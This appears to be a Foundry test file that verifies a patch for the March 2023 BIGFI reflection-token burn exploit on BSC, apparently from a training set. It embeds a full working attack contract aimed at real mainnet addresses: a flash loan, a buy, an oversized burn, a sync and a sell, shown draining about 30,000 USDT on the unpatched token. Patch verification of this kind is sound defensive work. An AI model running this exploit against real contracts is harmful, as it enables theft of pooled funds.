// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BIGFI (Mar 2023) reflection-token burn drain.
//
// The fix (patch/fix.diff): DxBurnToken.burn() converts the burned amount to reflection
// units at the current rate, requires the caller to hold that much _rOwned, and takes it
// off both _rOwned[msg.sender] and _rTotal (and _value off _tTotal), so a burn no longer
// moves currentRate = _rTotal / _tTotal or any other holder's balanceOf. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/DxBurnToken.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-03-BIGFI_exp --match-path test/BIGFI_patch.sol -vv

interface IERC20Min {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBIGFI is IERC20Min {
    function burn(uint256 amount) external;
}

interface ISwapFlashLoan {
    function flashLoan(address receiver, address token, uint256 amount, bytes memory params) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IBIGFI constant BIGFI = IBIGFI(0xd3d4B46Db01C006Fb165879f343fc13174a1cEeB);
IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
ISwapFlashLoan constant FLASH = ISwapFlashLoan(0x28ec0B36F0819ecB5005cAB836F4ED5a2eCa4D13);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPair constant PAIR = IPair(0xA269556EdC45581F355742e46D2d722c5F3f551a);

/// The DeFiHackLabs attack from test/BIGFI_exp.sol (testExploit + executeOperation), moved
/// into its own contract so it can run against both versions. Profit stays in this contract.
contract BIGFIAttacker {
    function run() external {
        FLASH.flashLoan(address(this), address(USDT), 200_000 * 1e18, new bytes(1));
    }

    function executeOperation(address, address, uint256 amount, uint256 fee, bytes calldata) external payable {
        USDTToBIGFI();
        uint256 burnAmount = BIGFI.totalSupply() - 2 * (BIGFI.totalSupply() / BIGFI.balanceOf(address(PAIR)));
        BIGFI.burn(burnAmount);
        PAIR.sync();
        BIGFIToUSDT();
        USDT.transfer(address(FLASH), amount + fee);
    }

    function USDTToBIGFI() internal {
        USDT.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(BIGFI);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            USDT.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    function BIGFIToUSDT() internal {
        BIGFI.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BIGFI);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BIGFI.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract BIGFIPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd3d4b46db01c006fb165879f343fc13174a1ceeb.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 26_685_503);
        vm.label(address(BIGFI), "BIGFI");
        vm.label(address(USDT), "USDT");
        vm.label(address(PAIR), "BIGFI/USDT pair");
        vm.label(address(FLASH), "SwapFlashLoan");
    }

    function _applyPatch() internal {
        vm.etch(address(BIGFI), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 rUsdt, uint256 rBigfi) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = USDT, token1 = BIGFI
        return (r0, r1);
    }

    /// Control: on the original token the burn collapses the pair's BIGFI reserve to 1 and the
    /// attacker keeps ~30,306 USDT.
    function test_vulnerable_burnDrainsPair() public {
        (uint256 usdtBefore,) = _reserves();
        BIGFIAttacker attacker = new BIGFIAttacker();
        attacker.run();
        (uint256 usdtAfter,) = _reserves();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT reserve before", usdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT reserve after", usdtAfter, 18);
        assertGt(profit, 30_000 ether, "vulnerable pair should be drained");
        assertLt(usdtAfter, usdtBefore - 30_000 ether, "pair lost its USDT");
    }

    /// The same attack against the patched token: the oversized burn() reverts, the flash loan
    /// unwinds, and the pair, its reserves and the flash pool are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 usdtBefore, uint256 bigfiBefore) = _reserves();
        uint256 pairUsdt = USDT.balanceOf(address(PAIR));
        uint256 pairBigfi = BIGFI.balanceOf(address(PAIR));
        uint256 flashUsdt = USDT.balanceOf(address(FLASH));
        uint256 supply = BIGFI.totalSupply();

        BIGFIAttacker attacker = new BIGFIAttacker();
        vm.expectRevert(bytes("Burn amount exceeds balance"));
        attacker.run();

        (uint256 usdtAfter, uint256 bigfiAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT reserve after", usdtAfter, 18);
        emit log_named_decimal_uint("patched: pair BIGFI reserve after", bigfiAfter, 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(usdtAfter, usdtBefore, "USDT reserve untouched");
        assertEq(bigfiAfter, bigfiBefore, "BIGFI reserve untouched");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdt, "pair USDT balance untouched");
        assertEq(BIGFI.balanceOf(address(PAIR)), pairBigfi, "pair BIGFI balance untouched");
        assertEq(USDT.balanceOf(address(FLASH)), flashUsdt, "flash pool untouched");
        assertEq(BIGFI.totalSupply(), supply, "supply untouched");
    }

    /// The attack's key step with an affordable amount: after the same 200,000 USDT buy, burning
    /// the attacker's whole balance empties it but leaves the pair's balanceOf exactly where it
    /// was, so a sync() has nothing to commit.
    function test_patched_burnDoesNotMovePairBalance() public {
        _applyPatch();
        address eve = makeAddr("eve");
        _buy(eve, 200_000 ether);
        uint256 pairBal = BIGFI.balanceOf(address(PAIR));
        uint256 bal = BIGFI.balanceOf(eve);
        uint256 supply = BIGFI.totalSupply();
        assertGt(bal, 0, "eve bought BIGFI");

        vm.prank(eve);
        BIGFI.burn(bal);

        assertEq(BIGFI.balanceOf(eve), 0, "burner's whole balance is gone");
        assertEq(BIGFI.totalSupply(), supply - bal, "supply drops by the burned amount");
        assertApproxEqAbs(BIGFI.balanceOf(address(PAIR)), pairBal, 1, "pair balanceOf unchanged by the burn");

        (, uint256 rBigfiBefore) = _reserves();
        PAIR.sync();
        (, uint256 rBigfiAfter) = _reserves();
        assertApproxEqAbs(rBigfiAfter, rBigfiBefore, 1, "sync() commits the same BIGFI reserve");

        // Burning more than you hold reverts.
        vm.prank(eve);
        vm.expectRevert(bytes("Burn amount exceeds balance"));
        BIGFI.burn(1 ether);
        emit log_named_decimal_uint("burned", bal, 18);
        emit log_named_decimal_uint("pair BIGFI balanceOf before", pairBal, 18);
        emit log_named_decimal_uint("pair BIGFI balanceOf after", BIGFI.balanceOf(address(PAIR)), 18);
    }

    /// Honest use still works on the patched token: buy, burn part, transfer, sell back.
    function test_patched_buyBurnTransferSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _buy(alice, 1_000 ether);
        uint256 got = BIGFI.balanceOf(alice);
        uint256 supply = BIGFI.totalSupply();
        assertGt(got, 0, "alice received BIGFI");

        uint256 burnAmt = got / 4;
        vm.prank(alice);
        BIGFI.burn(burnAmt);
        assertEq(BIGFI.totalSupply(), supply - burnAmt, "supply drops by the burned amount");
        assertApproxEqAbs(BIGFI.balanceOf(alice), got - burnAmt, 1, "alice's balance drops by the burned amount");

        vm.prank(alice);
        BIGFI.transfer(bob, got / 4);
        assertGt(BIGFI.balanceOf(bob), 0, "bob received BIGFI");

        uint256 left = BIGFI.balanceOf(alice);
        vm.startPrank(alice);
        BIGFI.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BIGFI);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(left, 0, path, alice, block.timestamp);
        vm.stopPrank();
        assertGt(USDT.balanceOf(alice), 0, "alice sold BIGFI for USDT");
        emit log_named_decimal_uint("alice BIGFI bought for 1,000 USDT", got, 18);
        emit log_named_decimal_uint("alice USDT from selling the rest", USDT.balanceOf(alice), 18);
    }

    function _buy(address who, uint256 usdtIn) internal {
        deal(address(USDT), who, usdtIn);
        vm.startPrank(who);
        USDT.approve(address(ROUTER), usdtIn);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(BIGFI);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(usdtIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }
}
